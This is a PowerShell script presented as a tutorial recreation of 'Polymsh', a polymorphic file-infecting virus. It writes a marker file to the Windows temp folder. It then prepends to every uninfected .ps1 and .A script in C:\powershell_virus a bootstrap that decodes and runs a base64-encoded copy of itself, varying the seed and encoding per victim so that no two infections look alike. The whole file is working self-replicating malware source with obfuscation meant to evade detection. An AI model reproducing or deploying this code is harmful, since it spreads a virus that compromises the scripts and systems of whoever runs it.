# =============================================================================
# Polymsh.ps1 - polymorphic PowerShell file infector (tutorial recreation).
# Tutorial sections: Infection methods / Polymorphism / Source code Bat/Polymsh.ps1.
#
# Behavior per run:
#   1. Infection method: writes the marker file C:\Windows\Temp\polymsh_flag.txt
#      containing exactly PS_VIRUS_INFECTED (no trailing newline).
#   2. Polymorphic infection: every uninfected *.ps1 / *.A script in
#      C:\powershell_virus gets a bootstrap prepended that decodes and executes
#      an encoded copy of this virus. Every victim receives its own mutation
#      seed and one of two bootstrap encodings (single or double base64), so no
#      two infections look alike.
# Pure ASCII + CRLF on purpose: Windows PowerShell 5.1 reads BOM-less .ps1/.A
# files as ANSI, and stable line endings keep the embedded copies byte-stable.
# =============================================================================

$ErrorActionPreference = 'Stop'

# --- Configuration (infection method) -----------------------------------------
$VirusDir   = 'C:\powershell_virus'
$VirusName  = 'Polymsh.ps1'
$MarkerPath = 'C:\Windows\Temp\polymsh_flag.txt'
$MarkerText = 'PS_VIRUS_INFECTED'
$Signature  = 'POLYMSH-INFECTED'

# --- Infection method: marker file --------------------------------------------
[IO.File]::WriteAllText($MarkerPath, $MarkerText)
$flagBytes = [IO.File]::ReadAllBytes($MarkerPath).Length
Write-Host "POLYMSH: infection method executed -> $MarkerPath ($flagBytes bytes)"

# --- Polymorphism: infect other PowerShell scripts in the virus dir -----------
$virusPath = Join-Path $VirusDir $VirusName
$selfText  = [IO.File]::ReadAllText($virusPath)
$b64       = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes($selfText))
$crlf      = [Environment]::NewLine

$newlyInfected = 0
foreach ($victim in (Get-ChildItem -LiteralPath $VirusDir -File | Where-Object { $_.Extension -eq '.ps1' -or $_.Extension -eq '.A' })) {
    if ($victim.FullName -ieq $virusPath) { continue }
    if (Select-String -LiteralPath $victim.FullName -Pattern $Signature -Quiet) {
        Write-Host "POLYMSH: already infected, skipping $($victim.Name)"
        continue
    }
    $seed = '{0:X8}' -f (Get-Random -Maximum 4294967295)

    # Two bootstrap variants; the choice is random per victim (polymorphism).
    if ((Get-Random -Maximum 2) -eq 0) {
        $head = ($crlf -join @(
            "# $Signature seed=$seed",
            "& ([ScriptBlock]::Create([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String('$b64'))))"
        )) + $crlf
    } else {
        $b64outer = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes($b64))
        $head = ($crlf -join @(
            "# $Signature seed=$seed",
            "`$s=[Text.Encoding]::ASCII.GetString([Convert]::FromBase64String('$b64outer'))",
            "& ([ScriptBlock]::Create([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String(`$s))))"
        )) + $crlf
    }

    $orig = [IO.File]::ReadAllText($victim.FullName)
    [IO.File]::WriteAllText($victim.FullName, $head + $orig)
    Write-Host "POLYMSH: infected $($victim.Name) (seed=$seed)"
    $newlyInfected++
}

Write-Host "POLYMSH: done. newly infected files: $newlyInfected"
